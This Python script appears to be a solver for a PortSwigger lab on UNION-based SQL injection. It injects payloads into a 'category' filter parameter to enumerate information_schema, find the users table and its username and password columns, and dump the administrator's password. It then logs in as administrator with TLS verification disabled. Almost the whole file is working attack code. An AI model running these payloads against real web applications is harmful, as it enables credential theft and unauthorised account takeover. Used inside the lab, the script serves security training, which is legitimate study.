#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection attack, listing the database contents on non-Oracle databases.
Enumerates information_schema to find the users table and dumps admin credentials.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def inject(lab_host: str, payload: str) -> str:
    resp = requests.get(
        f"https://{lab_host}/filter",
        params={"category": payload},
        verify=False,
    )
    return resp.text


def find_users_table(lab_host: str) -> str:
    text = inject(lab_host, "' UNION SELECT table_name,NULL FROM information_schema.tables--")
    match = re.search(r'(users[_a-z0-9]*)', text, re.IGNORECASE)
    return match.group(1) if match else None


def find_columns(lab_host: str, table: str) -> tuple:
    text = inject(lab_host, f"' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='{table}'--")
    cols = re.findall(r'((?:username|password)[_a-z0-9]*)', text, re.IGNORECASE)
    username_col = next((c for c in cols if 'user' in c.lower()), None)
    password_col = next((c for c in cols if 'pass' in c.lower()), None)
    return username_col, password_col


def dump_credentials(lab_host: str, table: str, ucol: str, pcol: str) -> tuple:
    text = inject(lab_host, f"' UNION SELECT {ucol},{pcol} FROM {table}--")
    match = re.search(r'administrator</.*?<.*?>([^<]{20,})<', text, re.DOTALL)
    if match:
        return "administrator", match.group(1).strip()
    pairs = re.findall(r'(administrator[^\s<]*)[^<]*<[^>]+>([^<]{8,})<', text)
    return pairs[0] if pairs else (None, None)


def login(lab_host: str, password: str) -> bool:
    s = requests.Session()
    r = s.get(f"https://{lab_host}/login", verify=False)
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    csrf = csrf.group(1) if csrf else ""
    r = s.post(f"https://{lab_host}/login",
               data={"csrf": csrf, "username": "administrator", "password": password},
               verify=False, allow_redirects=True)
    return "Log out" in r.text


def main():
    parser = argparse.ArgumentParser(description="SQLi enumerate information_schema and dump admin creds")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print("[*] Finding users table...")
    table = find_users_table(args.lab_host)
    print(f"[+] Users table: {table}")

    print("[*] Finding column names...")
    ucol, pcol = find_columns(args.lab_host, table)
    print(f"[+] Columns: {ucol}, {pcol}")

    print("[*] Dumping credentials...")
    username, password = dump_credentials(args.lab_host, table, ucol, pcol)
    print(f"[+] administrator : {password}")

    print("[*] Logging in...")
    if login(args.lab_host, password):
        print("[+] Logged in — lab solved.")
    else:
        print(f"[-] Login failed. Try manually with password: {password}")


if __name__ == "__main__":
    main()
